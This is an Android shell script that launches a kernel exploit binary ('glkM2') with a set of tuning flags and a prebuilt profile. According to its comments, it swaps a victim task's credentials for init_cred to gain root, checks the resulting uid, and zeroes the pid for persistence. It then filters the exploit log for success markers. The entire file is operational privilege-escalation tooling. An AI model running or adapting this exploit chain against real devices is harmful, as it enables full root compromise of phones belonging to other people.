#!/system/bin/sh
# The plain L5 chain with the now-verified address: child_task IS the victim.
#   cred=init_cred  ->  verify uid (free)  ->  pid=0 (durability)
#   $1 = tag
cd /data/local/tmp || exit 1
TAG=${1:-L}
LOG=/data/local/tmp/lb_$TAG.log
echo "tag=$TAG boot_id=$(cat /proc/sys/kernel/random/boot_id)"
env GLK_L5=1 GLK_SIGKICK=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 400 ./glkM2 --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
echo "rc=$?"
grep -E 'child_pid|L5: cred|L5: route|child uid|VICTIM IS|did not report|pid0' "$LOG" | tail -8
